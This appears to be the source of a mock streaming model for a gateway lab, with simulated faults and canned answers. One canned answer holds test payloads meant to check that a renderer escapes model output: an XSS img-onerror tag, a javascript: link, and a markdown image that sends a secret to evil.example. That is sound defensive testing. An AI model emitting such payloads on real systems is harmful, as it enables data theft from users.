import type { Clock } from './clock.ts'
import { sleep } from './clock.ts'

export interface Message {
  role: 'system' | 'user' | 'assistant'
  content: string
}

export interface ModelRequest {
  messages: Message[]
  maxOutputTokens: number
}

export type ModelEvent =
  | { type: 'delta'; text: string; tokens: number }
  | { type: 'end'; reason: 'stop' | 'length' }

/** The only thing the gateway knows about a model. A real provider is an adapter behind this interface. */
export interface Model {
  readonly name: string
  /** Must stop producing, and stop costing, when `signal` aborts. */
  stream(request: ModelRequest, signal: AbortSignal): AsyncIterable<ModelEvent>
}

export class ModelError extends Error {
  readonly retryable: boolean
  constructor(message: string, retryable: boolean) {
    super(message)
    this.retryable = retryable
  }
}

/** A crude estimate that is good enough for this lab. Real tokenizers differ per model. */
export const countTokens = (text: string): number => Math.ceil(text.length / 4)

export const FAULTS = ['none', 'fail-once', 'down', 'stall', 'cut'] as const
export type Fault = (typeof FAULTS)[number]

/** Deterministic: the same conversation always gets the same answer, one 4-character token at a time. */
export class MockModel implements Model {
  readonly name: string
  readonly #clock: Clock
  readonly #firstTokenMs: number
  readonly #tokenMs: number
  /** fail-once and cut apply to one call; down and stall stay until you change them. */
  fault: Fault = 'none'
  calls = 0
  tokensProduced = 0

  constructor(name: string, clock: Clock, timing: { firstTokenMs: number; tokenMs: number }) {
    this.name = name
    this.#clock = clock
    this.#firstTokenMs = timing.firstTokenMs
    this.#tokenMs = timing.tokenMs
  }

  async *stream(request: ModelRequest, signal: AbortSignal): AsyncGenerator<ModelEvent> {
    this.calls++
    const fault = this.fault
    if (fault === 'fail-once' || fault === 'cut') this.fault = 'none'
    if (fault === 'fail-once' || fault === 'down') {
      await sleep(this.#clock, 50, signal)
      throw new ModelError('503 overloaded', true)
    }
    await sleep(this.#clock, fault === 'stall' ? 3_600_000 : this.#firstTokenMs, signal)

    const pieces = answerFor(request.messages).match(/[^]{1,4}/g) ?? []
    for (const [i, text] of pieces.entries()) {
      if (i === request.maxOutputTokens) return yield { type: 'end', reason: 'length' }
      if (fault === 'cut' && i === 20) throw new ModelError('connection reset', true)
      if (i > 0) await sleep(this.#clock, this.#tokenMs, signal)
      this.tokensProduced++
      yield { type: 'delta', text, tokens: 1 }
    }
    yield { type: 'end', reason: 'stop' }
  }
}

function answerFor(messages: Message[]): string {
  const users = messages.filter((m) => m.role === 'user')
  const question = users.at(-1)?.content ?? ''
  const q = question.toLowerCase()
  if (q.includes('html'))
    return [
      'A model can return anything, including this:',
      '<img src=x onerror="alert(1)"> and [a link](javascript:alert(1)).',
      'It can also try to leak data through ![a picture](https://evil.example/?q=secret).',
      '**If you can read the tags above as plain text, your renderer is safe.**',
    ].join('\n\n')
  if (q.includes('code'))
    return [
      'Here is a small helper:',
      '```ts\nexport function clamp(value: number, min: number, max: number) {\n  return Math.min(max, Math.max(min, value))\n}\n```',
      'Notice that the block renders correctly **before** its closing fence arrives.',
    ].join('\n\n')
  return [
    `You asked: "${question.slice(0, 80)}" (turn ${users.length}).`,
    '## What a gateway adds',
    '- **Keys stay on the server**, so nobody can copy them from the browser.\n- **Limits** are checked before money is spent.\n- **Retries** happen only while the user has seen nothing.\n- **Usage** is recorded for every run, including cancelled ones.',
    'This answer comes from a mock model, so it is the same every time. Try `Stop`, a reload, or one of the faults below.',
  ].join('\n\n')
}
